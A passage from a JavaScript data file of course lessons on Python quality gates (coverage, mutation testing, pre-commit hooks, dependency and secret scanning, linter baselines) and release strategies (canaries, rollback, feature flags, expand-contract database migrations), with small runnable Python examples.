      p: ["`pytest --cov` counts which lines have run during the tests. A test without a single `assert` makes a line green just as well. So 100 % says: nothing crashed. It does **not** say that anybody looked at the results. In the case of the wrong price the coverage was 100 %, both branches had run, with 10 and with 60 minutes. The limit in between, 30 and 31, nobody had tried.",
          "In the other direction the number is honest: what has *not* run is certainly not tested. So read the report, not the percentage: is the missing part the error handling of the payment? Then write a test. Switch on `branch = true`, for with lines alone an `if` without `else` counts as complete although only one way was gone. And do not set a target of 95 % for the whole project; people reach it by testing getters. Useful is a demand on the **changed** lines, with `diff-cover`: whoever changes something, tests it."],
      c: ["warn","Executed is not checked. Coverage shows holes, not quality."], bad: ["test"], o: {"mem":{"l":"100 percent","c":["price(10); price(60) without an assert","coverage 100 %","checked: nothing"],"hl":[2]}},
      f: [["test","mem","bad","coverage 100 %"]], note: "[tool.coverage.run]  branch = true   ·   diff-cover coverage.xml --fail-under=90", m: ["price(10); price(60) without an assert","coverage 100 %","checked: nothing"] },
    { tag: "SOLUTION", n: "Test the tests", h: "How do you notice weak tests?", 
      p: ["Build a bug into your program and see whether a test becomes red. A **mutation test** does this by machine: `>` becomes `>=`, `+` becomes `-`, `30` becomes `31`, `return x` becomes `return None`. For each of these *mutants* the tests run. If one of them fails, the mutant is killed, good. If all remain green, it survives, and you have found a place where a bug would not be noticed. `minutes > 31` instead of `> 30` survived here, and that was the bug of Tuesday.",
          "Tools are **mutmut** and **cosmic-ray**. They are slow, because the tests run hundreds of times, so use them at night, and only for modules in which mistakes are expensive: prices, rights, billing. Not every survivor is a mistake: `>= 30` gives the same price at 30 minutes, so no test can kill it. The second way to better tests you know from the module on testing: **Hypothesis** thinks up the inputs itself and likes to try limits. A property such as \"a longer ride never costs less\" would have found this bug, too."],
      c: ["key","A mutant that survives = a bug that nobody would notice. At night, for the expensive modules."], on: ["test"], o: {"mem":{"l":"Test the tests","c":["> 30 becomes > 31, all tests stay green","mutant survives","nobody tests a ride of 31 minutes"],"hl":[2]}},
      f: [["test","mem","good","mutant survives"]], note: "mutmut run", m: ["> 30 becomes > 31, all tests stay green","mutant survives","nobody tests a ride of 31 minutes"] },
    { tag: "CONCEPT", n: "Before the commit", h: "What does pre-commit do?", 
      p: ["Git can start a program before each commit, a *hook*. The tool **pre-commit** manages these: a file `.pre-commit-config.yaml` lists them, `pre-commit install` sets them up, and from then on they run on the changed files only. If one fails, or changes a file, there is no commit. **prek** does the same with the same file, written in Rust and quicker. Good hooks are Ruff, its formatter, a search for keys, a check for large files, and `uv lock --check`.",
          "What takes more than three seconds does not belong in there. Otherwise everybody writes `git commit --no-verify`, and then the quick ones are lost as well. Types and tests rather belong before the push, or only into the pipeline. And since hooks can be skipped, the pipeline runs them again: `pre-commit run --all-files`. A trap: hooks have versions of their own. If Ruff in the hook is 0.15 and in `uv.lock` another one, they argue about a line for ever. Use a `local` hook with `uv run ruff`."],
      c: ["key","Hooks: under three seconds, only changed files. Convenience, not protection; the pipeline repeats them."], on: ["fast"], o: {"mem":{"l":"Before the commit","c":["a key AKIA… in settings.py","hook gitleaks","no commit, the key never leaves the laptop"],"hl":[2]}},
      f: [["fast","mem","good","hook gitleaks"]], note: "pre-commit install   ·   pre-commit run --all-files", m: ["a key AKIA… in settings.py","hook gitleaks","no commit, the key never leaves the laptop"] },
    { tag: "CONCEPT", n: "Security", h: "In which four places do you look?", 
      p: ["**Your code:** the `S` rules of Ruff, taken from Bandit, find `eval`, `shell=True`, SQL put together from text, `verify=False`. For deeper paths, from the input to the dangerous place, there are CodeQL and Semgrep. **The packages:** `pip-audit` or `uv audit`, still a preview in 2026, compares the lock file with a public list of known holes. **Secrets:** gitleaks looks for keys, in the whole history too. **The image:** Trivy or Grype look at the system packages under your program.",
          "Two of these have rules of their own. If a key was in the repository, it is burnt: **revoke it first**, then clean up; deleting the line changes nothing, for the history is copied everywhere. And check the packages not only at a change but every night, since new holes become known without your doing anything. So that you know in an emergency which services contain a certain package, create a parts list for each image, an **SBOM**. Then the question \"are we affected?\" takes a minute instead of two days."],
      c: ["key","Code, packages, secrets, image. Packages every night. A key found means: revoke at once."], on: ["safe"], o: {"mem":{"l":"Security","c":["a hole becomes known on Sunday","your last commit was on Friday","only a nightly run sees it"],"hl":[2]}},
      f: [["safe","mem","good","your last commit was on Friday"]], note: "uv export --format requirements-txt | pip-audit -r /dev/stdin --disable-pip", m: ["a hole becomes known on Sunday","your last commit was on Friday","only a nightly run sees it"] },
    { tag: "PROBLEM", n: "Too many alarms", h: "What do you do with 61 findings?", 
      p: ["A scanner on its first day reports 61 holes. If each of them blocks the pipeline, work stops, and on the third day somebody switches the scanner off. If none blocks, nobody reads them. So sort: is there a repaired version? Is it serious? And is the place **reachable**, do you use this function at all? A hole in the XML part of a library of which you only use the JSON part can wait until the next normal update. From 61 perhaps two remain, and those are done today.",
          "Exceptions get a reason and an **end date**, so that they do not become permanent. The best protection is boring: small updates every week by a bot, Renovate or Dependabot, instead of a large one each year. But not too quickly either: malicious versions of well-known packages are mostly discovered within hours or a few days. With `exclude-newer = \"7 days\"` uv takes nothing that is younger than a week. For a real security update you make an exception."],
      c: ["warn","If everything is an alarm, nothing is. Sort by: repairable, serious, reachable."], bad: ["safe"], o: {"mem":{"l":"Too many alarms","c":["61 found → 23 repairable → 9 serious","reachable from your code","2 to do today"],"hl":[2]}},
      f: [["safe","mem","bad","reachable from your code"]], note: "[tool.uv]  exclude-newer = \"7 days\"", m: ["61 found → 23 repairable → 9 serious","reachable from your code","2 to do today"] },
    { tag: "SOLUTION", n: "Old code", h: "How do you begin with 412 findings?", 
      p: ["Nobody repairs 412 places in one go, and nobody should: a change without a test in old code is a risk of its own. Use a **ratchet**. Write down the present findings as a *baseline*. From now on every **new** one is red, the known ones are only counted. If their number sinks, the baseline sinks too, and can never rise again. In this way the old code gets better wherever somebody works anyway, and the new code is clean from the first day.",
          "Ruff offers `--add-noqa`, which writes an exception at every present place, and `per-file-ignores` for whole folders. mypy has `overrides` for each module. For numbers such as the coverage of the changed lines ten lines of Python are enough. The order: first the format, in one commit; then `F` rules, these are often real bugs; then types for the most important module; then the rest. Per week a small step, always as a pull request of its own that contains nothing else."],
      c: ["key","Baseline: the old is tolerated, the new is not. It turns in one direction only."], on: ["code"], o: {"mem":{"l":"Old code","c":["412 findings on the first day","new: red, old: counted","after nine months 0, without a standstill"],"hl":[2]}},
      f: [["code","mem","good","new: red, old: counted"]], note: "ruff check --add-noqa .   # then every new finding is red", m: ["412 findings on the first day","new: red, old: counted","after nine months 0, without a standstill"] },
    { tag: "TRADE-OFF", n: "What blocks?", h: "When may a check stop the merge?", 
      p: ["A gate costs everybody time, on every change. So it must be **clear**, right or wrong and nothing in between; **quick**; and **repairable at once** by the one who sees it. Format, lint, types, tests and found secrets fulfil this. A hole without a repaired version does not: nobody can do anything, and everybody stands still. Numbers such as coverage or complexity belong as a comment into the pull request, where a human decides. Slow things run at night and create a ticket.",
          "Go through the gates once every half year. Which has not found anything in this time? Which is always skipped? Delete it without regret. And no tool replaces the second person: whether the price is *meant* like that, whether the name is understandable, whether this feature should exist at all, no gate says. But whoever does not have to look for blanks and forgotten imports any more has the head free for exactly these questions. That is the real gain."],
      c: ["key","Blocks only what is clear, quick and repairable at once. The rest informs. Delete what nobody heeds."], on: ["fast"], o: {"mem":{"l":"What blocks?","c":["hole without a repaired version blocks","nobody can merge","on the third day the scanner is switched off"],"hl":[2]}},
      f: [["fast","mem","good","nobody can merge"]], note: "required checks: quick, tests, secrets", m: ["hole without a repaired version blocks","nobody can merge","on the third day the scanner is switched off"] },
    { tag: "RECAP", n: "The gates", h: "What do you take along?", 
      p: ["Quick to slow: format and lint in the editor and at the commit, types and tests in the pull request, mutants and package holes at night. Settings in one file, the same tools everywhere, binding only in the pipeline. Coverage shows what is missing, mutants show what is weak. Keys that were found are revoked. Exceptions have a reason and an end. Old code gets a ratchet instead of a crusade. And only what is clear and repairable stops anybody.",
          "At the bike rental company the three bugs would not get through today: the type checker reports the `None`, the nightly audit the package, and a surviving mutant the limit of 30 minutes. The answer to a push still comes after 40 seconds. But one thing remains. On Friday a change passed all the gates and was wrong nevertheless: the new price table was correct, only nobody had thought of the holiday in the neighbouring town. Such things show only in real operation. How to get there **carefully** is the next lesson."],
      c: ["key","Each gate finds its own kind. What none of them finds, production shows. Carefully, please."], on: ["test"], o: {"mem":{"l":"The gates","c":["green, checked by two people","and still wrong","5 % of the customers see it first, not all"],"hl":[2]}},
      f: [["test","mem","good","and still wrong"]], note: "next: release strategies", m: ["green, checked by two people","and still wrong","5 % of the customers see it first, not all"] },
  ],
  code: { title: 'PYTHON', name: "mini_linter.py", src: `import ast, re
from collections import Counter

class Linter(ast.NodeVisitor):
    """Four rules as Ruff has them: patterns in the syntax tree, nothing is executed."""
    def __init__(self): self.found, self.imports, self.used = [], {}, set()
    def report(self, node, code, text): self.found.append((node.lineno, code, text))
    def visit_Import(self, node):
        for a in node.names: self.imports[(a.asname or a.name).split(".")[0]] = node
    visit_ImportFrom = visit_Import
    def visit_Name(self, node): self.used.add(node.id)
    def visit_FunctionDef(self, node):
        for d in node.args.defaults:
            if isinstance(d, (ast.List, ast.Dict, ast.Set)): self.report(d, "B006", "mutable default, shared by all calls")
        self.generic_visit(node)
    def visit_ExceptHandler(self, node):
        if node.type is None: self.report(node, "E722", "bare except catches Ctrl+C too")
        if all(isinstance(s, ast.Pass) for s in node.body): self.report(node, "S110", "the error is swallowed")
        self.generic_visit(node)
    def visit_Compare(self, node):
        if any(isinstance(o, (ast.Eq, ast.NotEq)) and isinstance(c, ast.Constant) and c.value is None for o, c in zip(node.ops, node.comparators)):
            self.report(node, "E711", "compare with None by 'is'")
        self.generic_visit(node)

def lint(source):
    linter = Linter(); linter.visit(ast.parse(source))
    for name, node in linter.imports.items():
        if name not in linter.used: linter.report(node, "F401", f"{name} is imported but not used")
    lines = source.splitlines()
    for line, code, text in sorted(linter.found):
        allowed = re.search(r"# noqa: ([A-Z0-9, ]+)", lines[line - 1])
        if not (allowed and code in re.split(r"[ ,]+", allowed[1])): yield line, code, text

CODE = """import os, json
import sys  # noqa: F401

def add(ride, rides=[]):
    try:
        rides.append(json.loads(ride))
    except:
        pass
    if ride == None: return []
    return rides
"""
findings = list(lint(CODE))
for line, code, text in findings: print(f"line {line:2}  {code}  {text}")

baseline = Counter(code for _, code, _ in findings)                     # the ratchet: this many are tolerated
later = CODE.replace("import os, json", "import json") + "\\ndef stop(at={}): return at\\n"
known, new = [], []
for line, code, text in lint(later):
    (known if baseline[code] > 0 else new).append((line, code)); baseline[code] -= 1
print("\\nafter the next change: known", known, "| new", new, "→", "red" if new else "green")`, out: `line  1  F401  os is imported but not used
line  4  B006  mutable default, shared by all calls
line  7  E722  bare except catches Ctrl+C too
line  7  S110  the error is swallowed
line  9  E711  compare with None by 'is'

after the next change: known [(4, 'B006'), (7, 'E722'), (7, 'S110'), (9, 'E711')] | new [(12, 'B006')] → red
` },
  codes: [{ title: 'PYTHON', name: "test_the_tests.py", src: `import ast, copy, sys

SOURCE = """
def price(minutes):
    if minutes > 30:
        return 1 + (minutes - 30) * 0.1
    return 1
"""
def load(tree):
    space = {}; exec(compile(tree, "price.py", "exec"), space); return space["price"]

def coverage(test, price):
    """Which lines of price run during the test?"""
    code, seen = price.__code__, set()
    def trace(frame, event, arg):
        if frame.f_code is code:
            if event == "line": seen.add(frame.f_lineno)
            return trace
    old = sys.gettrace(); sys.settrace(trace)
    try: test(price)
    finally: sys.settrace(old)
    lines = {n.lineno for n in ast.walk(ast.parse(SOURCE)) if isinstance(n, ast.stmt) and not isinstance(n, ast.FunctionDef)}
    return len(seen & lines) / len(lines)

def mutants(tree):
    """Each copy contains exactly one small bug."""
    for i, node in enumerate(ast.walk(tree)):
        def changed(change):
            new = copy.deepcopy(tree); change(list(ast.walk(new))[i]); return new
        if isinstance(node, ast.Compare) and isinstance(node.ops[0], ast.Gt):
            yield "minutes >= 30", changed(lambda n: n.ops.__setitem__(0, ast.GtE()))
            yield "minutes < 30", changed(lambda n: n.ops.__setitem__(0, ast.Lt()))
        if isinstance(node, ast.BinOp) and type(node.op) in (ast.Add, ast.Mult, ast.Sub):
            other = {ast.Add: ast.Sub, ast.Mult: ast.Div, ast.Sub: ast.Add}[type(node.op)]
            yield f"{ast.unparse(node)} with {other.__name__}", changed(lambda n: setattr(n, "op", other()))
        if isinstance(node, ast.Constant): yield f"{node.value} → {node.value + 1} (line {node.lineno})", changed(lambda n: setattr(n, "value", n.value + 1))

def without_assert(p): p(10); p(60)
def usual(p): assert p(10) == 1; assert p(60) == 4
def with_limits(p): usual(p); assert p(30) == 1; assert abs(p(31) - 1.1) < 1e-9

tree = ast.parse(SOURCE)
for test in (without_assert, usual, with_limits):
    alive = []
    for name, mutant in mutants(tree):
        try: test(load(mutant)); alive.append(name)
        except AssertionError: pass
    total = len(list(mutants(tree)))
    print(f"{test.__name__:15} coverage {coverage(test, load(tree)):.0%}   mutants killed {total - len(alive)}/{total}", *(f"\\n     survives: {a}" for a in alive[:3]))
print("The last one is equivalent: at exactly 30 minutes both give 1. No test can kill it.")`, out: `without_assert  coverage 100%   mutants killed 0/10 
     survives: minutes >= 30 
     survives: minutes < 30 
     survives: 1 → 2 (line 5)
usual           coverage 100%   mutants killed 8/10 
     survives: minutes >= 30 
     survives: 30 → 31 (line 3)
with_limits     coverage 100%   mutants killed 9/10 
     survives: minutes >= 30
The last one is equivalent: at exactly 30 minutes both give 1. No test can kill it.
` }, { title: 'PYTHON', name: "types_as_a_gate.py", lib: "mypy", src: `import tempfile
from pathlib import Path
from mypy import api

HEAD = """
from dataclasses import dataclass
import json

@dataclass
class Ride:
    id: int
    price: float

RIDES = {811: Ride(811, 2.5)}
def find(id: int) -> Ride | None:
    return RIDES.get(id)
"""
versions = {
    "without asking": "def total(id: int) -> float:\\n    return find(id).price + 1\\n",
    "asked": "def total(id: int) -> float:\\n    ride = find(id)\\n    if ride is None: raise LookupError(id)\\n    return ride.price + 1\\n",
    "Any from json": "def total(text: str) -> float:\\n    ride = json.loads(text)\\n    return ride.prise + 1  # misspelt\\n",
}
with tempfile.TemporaryDirectory() as folder:
    files = {name: Path(folder) / f"rides_{i}.py" for i, name in enumerate(versions)}
    for name, file in files.items(): file.write_text(HEAD + versions[name])
    for options in ([], ["--strict"]):
        out, _, code = api.run([*map(str, files.values()), "--cache-dir", str(Path(folder) / "cache"), "--no-error-summary", *options])
        print("strict:" if options else "normal:", "exit code", code)
        for name, file in files.items():
            errors = [line.split("error: ")[1] for line in out.splitlines() if file.name in line and "error: " in line]
            print(f"  {name:15}", errors[0] if errors else "nothing")`, out: `normal: exit code 1
  without asking  Item "None" of "Ride | None" has no attribute "price"  [union-attr]
  asked           nothing
  Any from json   nothing
strict: exit code 1
  without asking  Item "None" of "Ride | None" has no attribute "price"  [union-attr]
  asked           nothing
  Any from json   Returning Any from function declared to return "float"  [no-any-return]
` }, { title: 'PYTHON', name: "settings.toml", norun: true, src: `# ---- pyproject.toml ----
[tool.ruff]
line-length = 120
target-version = "py314"

[tool.ruff.lint]
select = ["F", "E", "W", "I", "B", "UP", "S", "ASYNC", "DTZ", "RUF100"]
[tool.ruff.lint.per-file-ignores]
"tests/**" = ["S101"]                                              # assert is the point there

[tool.mypy]
strict = true
warn_unreachable = true
[[tool.mypy.overrides]]
module = "rides.legacy.*"                                          # becomes shorter from month to month
disallow_untyped_defs = false

[tool.coverage.run]
branch = true

[tool.uv]
exclude-newer = "7 days"

# ---- .pre-commit-config.yaml ----
# repos:
#   - repo: local                                                  # the versions from uv.lock, not others
#     hooks:
#       - {id: ruff,   name: ruff,   entry: uv run ruff check --fix, language: system, types: [python]}
#       - {id: format, name: format, entry: uv run ruff format,      language: system, types: [python]}
#       - {id: lock,   name: lock,   entry: uv lock --check, language: system, pass_filenames: false, files: ^pyproject.toml$}
#   - repo: https://github.com/gitleaks/gitleaks
#     rev: <fixed version>
#     hooks: [{id: gitleaks}]
#
# ---- nightly run ----
#   on: {schedule: [{cron: "17 3 * * *"}]}
#   steps: … uv sync --locked · pip-audit · mutmut run · trivy image …` }],
  quiz: [["The coverage is 100 %. What do you know for certain?",["All results are checked","Each line has run at least once","There are no bugs"],1,"A test without an assert covers lines as well."],["A key for the cloud has been committed and pushed. What comes first?",["Delete the line","Make the repository private","Revoke the key"],2,"It is in the history and perhaps copied already."],["How do you introduce a linter with 412 findings in old code?",["With a baseline: only new findings are red","With one large pull request","Not at all"],0,"The ratchet turns in one direction only."]],
  cheat: ["Order: editor → commit (< 3 s) → pull request (minutes) → night. Binding is only the pipeline.","`ruff format --check .` · `ruff check .` with F, E, I, B, UP, then S, ASYNC, DTZ. `# noqa: RULE - reason`.","One type checker as the gate, strict by module, `# type: ignore[code]`, beware of `Any`.","Coverage with `branch = true` shows holes, not quality. Demand it for changed lines.","Mutation test: a surviving mutant is a bug nobody would notice. At night, for prices and rights.","pre-commit / prek: convenience; the pipeline repeats it. Same versions as in `uv.lock`.","Security: Ruff S, pip-audit nightly, gitleaks, image scanner, SBOM. Key found → revoke first.","Old code: baseline, new findings are red. A gate must be clear, quick, repairable."],
}),
/* == end quality-gates-python == */
/* == release-strategies-python == */
'release-strategies-python': lesson({
  min: 37,
  learn: ["Keep deploying and releasing apart","Choose between rolling, blue-green and canary","Judge a canary with numbers and roll back automatically","Build feature flags that stay the same for each customer","Change the database while two versions are running","Avoid locks in migrations"],
  met: ["Input", "Operation", "Result"],
  boxes: [["old","Version 1","server","runs, is known"],["new","Version 2","gear","perhaps wrong"],["flag","The switch","lock","who sees it?"],["db","The database","layers","serves both"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Friday, 16:40", h: "How many customers notice your mistake?", 
      p: ["A new price table passed all the gates. It was checked by two people and deployed on Friday at 16:40, for everybody. In the neighbouring town there was a holiday, and the new code took the wrong table there: a ride cost 0 €. Nobody noticed until 18:50. Then the old image was looked for, the person who knew the way back was on the train, and at 19:30 it was over. 2,900 rides for nothing.",
          "A mistake like this one will happen again, no gate finds everything. So the question is a different one: **how many** customers meet it, **how long** does it last, and **how quickly** are you back? If five percent had seen the new prices first, and a comparison had raised the alarm after ten minutes, it would have been eleven rides. This lesson shows the tools: releasing in steps, switches in the code, and the most difficult part, the database, which always serves both versions."],
      c: ["key","Mistakes reach production. Decide beforehand how many people meet them and how you get back."], on: ["new"], o: {"mem":{"l":"Friday, 16:40","c":["all customers, noticed after 130 min","2,900 rides wrong","5 % and 10 minutes: 11 rides"],"hl":[2]}},
      f: [["new","mem","good","2,900 rides wrong"]], note: "damage = customers × time × severity", m: ["all customers, noticed after 130 min","2,900 rides wrong","5 % and 10 minutes: 11 rides"], hub: [["java","deployment-strategies"],["docker","zero-downtime-docker"]] },
    { tag: "CONCEPT", n: "Two words", h: "What is the difference between deploying and releasing?", 
      p: ["**Deploying** means: the new code runs in production. **Releasing** means: customers use the new function. Whoever does both at the same moment has a tense evening each time. If you separate them, deploying becomes boring, and that is the goal: the code for the new prices has been running since Tuesday, but is switched off. On Thursday the team sees them, on Monday five percent of the customers, a week later all of them.",
          "This is also what makes small changes possible. Half a function can be merged into main when nobody sees it, and there is no branch that lives for three weeks and hurts when it is merged. The pipeline then deploys every merge, several times a day. Each of these deployments contains little, so if something breaks, the cause is among thirty lines and not among three thousand. Teams that deploy often have *fewer* failures and not more; this has been measured for years in the DORA studies."],
      c: ["key","Deploying = code runs. Releasing = customers see it. Separate the two, and both become small."], on: ["flag"], o: {"mem":{"l":"Two words","c":["Tuesday: deployed, switched off","Monday: 5 % of the customers","a mistake is a switch away"],"hl":[2]}},
      f: [["flag","mem","good","Monday: 5 % of the customers"]], note: "if flags.on(\"new_prices\", customer): …", m: ["Tuesday: deployed, switched off","Monday: 5 % of the customers","a mistake is a switch away"] },
    { tag: "CONCEPT", n: "Three ways", h: "How does the new version replace the old one?", 
      p: ["**Recreate**: stop the old, start the new. There is a gap, but never two versions at once; right for beat or a nightly job. **Rolling**: one pod after another, the default of Kubernetes, without extra cost. For some minutes both versions answer, and the way back is another rolling update. **Blue-green**: the new version is built up completely beside the old one, tried out, and then the traffic is switched over in one go. The way back takes a second, because the old one is still there.",
          "Blue-green costs twice the machines for a short time, and all customers still get the new version at the same moment. None of the three protects against the mistake of Friday: the pods were healthy, `/readyz` said yes, the prices were wrong. A probe asks whether the program runs, not whether it calculates correctly. What they do have in common, except the first: for a time **both versions run side by side**, with one database, one queue, one cache. Keep this in mind, the second half of the lesson lives on it."],
      c: ["key","Rolling is the default, blue-green has the quickest way back. None of them notices a wrong price."], on: ["old"], o: {"mem":{"l":"Three ways","c":["rolling update with a wrong price table","probes green","after 3 minutes all customers have it"],"hl":[2]}},
      f: [["old","mem","good","probes green"]], note: "strategy: {rollingUpdate: {maxSurge: 1, maxUnavailable: 0}}", m: ["rolling update with a wrong price table","probes green","after 3 minutes all customers have it"] },
    { tag: "CONCEPT", n: "The canary", h: "What do you try out on 5 percent?", 
      p: ["Miners took canaries with them, because the birds noticed gas before the people did. A **canary release** sends a small part of the real traffic to the new version, 5 %, and compares its numbers with those of the old one *at the same time*. If they are as good, it becomes 20 %, 50 %, 100 %. If they are worse, the part goes back to 0. In Kubernetes **Argo Rollouts** or **Flagger** do this, together with the ingress or a service mesh; with a load balancer in the cloud it is two weights.",
          "What do you compare? Technical numbers first: the rate of 5xx, the p99 of the response time. But above all one of the **business**: average price per ride, share of completed payments. The mistake of Friday would have been visible only there, `0 €` is a perfectly successful request. And compare with the old version of *now* and not of yesterday, since on Friday evening everything is different from Friday noon anyway."],
      c: ["key","A small part, compared at the same time with the old version, technically and by a business number."], on: ["new"], o: {"mem":{"l":"The canary","c":["canary 5 %: errors 0.4 %, price 0.00 €","old version: errors 0.4 %, price 3.10 €","stop"],"hl":[2]}},
      f: [["new","mem","good","old version: errors 0.4 %, price 3.10 €"]], note: "steps: [{setWeight: 5}, {pause: {duration: 10m}}, {analysis: …}, {setWeight: 20}, …]", m: ["canary 5 %: errors 0.4 %, price 0.00 €","old version: errors 0.4 %, price 3.10 €","stop"] },
    { tag: "THEORY", n: "How long to wait?", h: "When do you know enough?", 
      p: ["After 100 requests the canary has two errors, the old version 0.5 %. Is the new one worse? Perhaps, perhaps chance: with 0.5 % a hundred requests contain two or more errors in 9 % of all cases. After 2,000 requests with 40 errors there is no doubt. A **test for two proportions** calculates how often chance alone would bring such a difference; below 1 % you stop. The rarer the event, the more requests it takes. A rule of thumb: wait until the *old* version would have had about ten errors in the same number.",
          "From this follows how large the part must be. With 400 requests per second 5 % are enough, there you have 12,000 after ten minutes. A service with 20 requests per hour learns nothing from a canary in a week; there blue-green with a test by hand is more honest. And do not look at the numbers every minute with the intention of stopping at the first bad one: whoever looks a hundred times finds something by chance. Fixed steps, a fixed minimum number, a clear limit."],
      c: ["key","Few requests prove nothing. First a minimum number, then a clear limit, fixed beforehand."], on: ["new"], o: {"mem":{"l":"How long to wait?","c":["100 requests, 2 errors, expected 0.5","happens by chance in 9 % of cases","no proof yet"],"hl":[2]}},
      f: [["new","mem","good","happens by chance in 9 % of cases"]], note: "z = (p₂ − p₁) / √(p(1 − p)(1/n₁ + 1/n₂))", m: ["100 requests, 2 errors, expected 0.5","happens by chance in 9 % of cases","no proof yet"] },
    { tag: "SOLUTION", n: "The way back", h: "How do you get back within a minute?", 
      p: ["Going back must be **one** command that everybody knows and that has been practised: switch off the flag, set the weight to 0, `kubectl rollout undo`, or deploy the previous digest. It does not build anything, since the old image lies in the registry. First go back, then look for the cause. Whoever repairs *forward* under pressure, with a quick fix through all the gates, needs forty minutes with customers watching, and often builds in the second mistake.",
          "Better still, no human being decides: the analysis stops the canary, sets it back and reports it. The people come afterwards. And there are things which cannot be taken back: a deleted column, sent e-mails, an event with a new format in the queue. Look for these before the deployment, \"what happens if we go back after an hour?\" If the answer is \"it does not work any more\", the change is too large and needs an intermediate step. How this is done with the database is shown after the switches."],
      c: ["key","First back, then search. One practised command, no new build. Check beforehand what cannot be undone."], on: ["old"], o: {"mem":{"l":"The way back","c":["canary worse, p < 1 %","weight 5 → 0, automatically","40 seconds, a message to the team"],"hl":[2]}},
      f: [["old","mem","good","weight 5 → 0, automatically"]], note: "kubectl argo rollouts abort rides   ·   kubectl rollout undo deployment/rides", m: ["canary worse, p < 1 %","weight 5 → 0, automatically","40 seconds, a message to the team"] },
    { tag: "CONCEPT", n: "Feature flags", h: "How does a switch in the code work?", 
      p: ["A **feature flag** is an `if` whose condition can be changed while the program is running. The value comes from a table, from Redis, or from a service such as Unleash or LaunchDarkly; **OpenFeature** is a common interface in front of these. What matters is that a customer always gets the **same** answer. So do not use `random() < 0.05`, but a number calculated from the customer: `crc32(\"new_prices:812\") % 100 < 5`. When 5 become 20, the first five are among them, nobody jumps to and fro.",
          "The name of the flag belongs into the calculation. Otherwise it is always the same five percent who get everything new first, and in the end you compare two groups which differ in ten things. Ask the flag **once** at the beginning of a request and hand the answer on, so that the price in the list and the one on the invoice come from the same table. And if the flag service does not answer, the default applies, which is always the old behaviour. The program must be able to start without it."],
      c: ["key","crc32(flag + customer) % 100 < percent. Stable, different for each flag, asked once per request."], on: ["flag"], o: {"mem":{"l":"Feature flags","c":["random() < 0.05 at each request","list 3.10 €, invoice 2.60 €","with the hash: always the same"],"hl":[2]}},
      f: [["flag","mem","good","list 3.10 €, invoice 2.60 €"]], note: "zlib.crc32(f\"{flag}:{customer}\".encode()) % 100 < percent", m: ["random() < 0.05 at each request","list 3.10 €, invoice 2.60 €","with the hash: always the same"] },
    { tag: "PROBLEM", n: "Old switches", h: "What do flags cost?", 
      p: ["Each flag doubles the number of possible programs: ten of them are 1,024 combinations, and your tests know two. In 2012 the trading company Knight Capital lost over 400 million dollars in 45 minutes, because a flag was used again whose old code still ran on one of eight servers. So a flag has an **owner** and an **end date**, and when it is at 100 % the old way is removed from the code within two weeks. A test may become red when a flag is older than its date.",
          "Distinguish the kinds. A *release flag* lives for days or weeks. An *experiment* needs equal groups and a question. An *emergency switch* (\"no recommendations when overloaded\") stays for ever, and has to be tried out regularly. *Rights* (\"customer has the premium tariff\") are no flag at all but belong to the data. And never put an old and a new way into twenty places: one `if`, as far outside as possible, which chooses between two functions. Then removing it is one line."],
      c: ["warn","Ten flags = 1,024 programs. Each gets an owner and an end date, and is removed."], bad: ["flag"], o: {"mem":{"l":"Old switches","c":["flag at 100 % since March, the old way still in the code","somebody switches it off by mistake","nobody has tested the old way for months"],"hl":[2]}},
      f: [["flag","mem","bad","somebody switches it off by mistake"]], note: "FLAGS = {\"new_prices\": Flag(owner=\"team-prices\", until=\"2027-01-31\")}", m: ["flag at 100 % since March, the old way still in the code","somebody switches it off by mistake","nobody has tested the old way for months"] },
    { tag: "PROBLEM", n: "Two versions", h: "Why does renaming a column break everything?", 
      p: ["You rename the column `price` to `price_cents`. The migration runs, then the rolling update. For three minutes the old pods still ask for `price`, and get *column does not exist*. If you first exchange the pods and then migrate, it is the new ones that fail. There is **no** right order for this change. And if you want to go back afterwards, the old image does not fit the new table any more: the way back is blocked.",
          "The same applies to everything that both versions share. A task in the queue with a new argument, which an old worker fetches: `TypeError`. An entry in the cache that the new version has written and the old one cannot read. An API whose field has disappeared while the app on the phone still shows it. The rule is always: a change must fit the version **before** and the version **after** it. If it does not, divide it into several which do."],
      c: ["warn","During a deployment old and new share the database. Every single step must fit both."], bad: ["db"], o: {"mem":{"l":"Two versions","c":["ALTER TABLE ride RENAME price TO price_cents","the old pods still run for 3 minutes","column \"price\" does not exist"],"hl":[2]}},
      f: [["db","mem","bad","the old pods still run for 3 minutes"]], note: "always compatible: N and N−1 at the same time", m: ["ALTER TABLE ride RENAME price TO price_cents","the old pods still run for 3 minutes","column \"price\" does not exist"] },
    { tag: "SOLUTION", n: "Expand, contract", h: "How do you change it all the same?", 
      p: ["In five small steps, each of them a deployment of its own. **Expand**: add the new column, empty and permitted to be empty; the old code does not notice it. **Write both**: the new code writes `price` *and* `price_cents`, but still reads the old one. **Fill up**: a job completes the old rows, in small portions. **Read new**: now the code reads `price_cents`, and still writes both. Look at it for a few days. **Contract**: the code forgets the old column, and only afterwards it is deleted.",
          "After each step you can go back by one, for the version before it still works. It takes a week instead of an hour, but nobody has to work at night for it, and most of the time is waiting. Django and Alembic help with a trap at the end: the ORM names all the columns in its queries. So first remove the field from the model and deploy, *then* delete the column; with Django this is `SeparateDatabaseAndState`. For the queue: first workers that understand both forms, then senders with the new one."],
      c: ["key","Expand → write both → fill up → read new → contract. Each step can be taken back."], on: ["db"], o: {"mem":{"l":"Expand, contract","c":["5 small deployments in a week","after each one the version before still works","no gap, no night shift"],"hl":[2]}},
      f: [["db","mem","good","after each one the version before still works"]], note: "op.add_column(\"ride\", sa.Column(\"price_cents\", sa.Integer, nullable=True))", m: ["5 small deployments in a week","after each one the version before still works","no gap, no night shift"] },
    { tag: "THEORY", n: "Locks", h: "Why does the shop stand still for four minutes?", 
      p: ["A migration may be correct and still stop everything. `ALTER TABLE` needs a lock that nobody else may hold. If a long report is just reading the table, the `ALTER` waits for it, and **all** queries that come afterwards wait behind the `ALTER`. The remedy is `SET lock_timeout = '2s'`: if it does not get the lock in time, it gives up and tries again later. That is a line which belongs into every migration.",
          "What is quick in PostgreSQL: a column that may be empty, or one with a constant default. What is slow: a new type, for which the table is rewritten. An index is built with `CREATE INDEX CONCURRENTLY`, outside of a transaction, and writing goes on meanwhile. `NOT NULL` for a large table is done in two steps: a `CHECK … NOT VALID`, then `VALIDATE CONSTRAINT`. And filling up runs in portions of 1,000 rows with a commit after each one, as a job and not inside the migration. **squawk** or `django-migration-linter` find such things in the pipeline."],
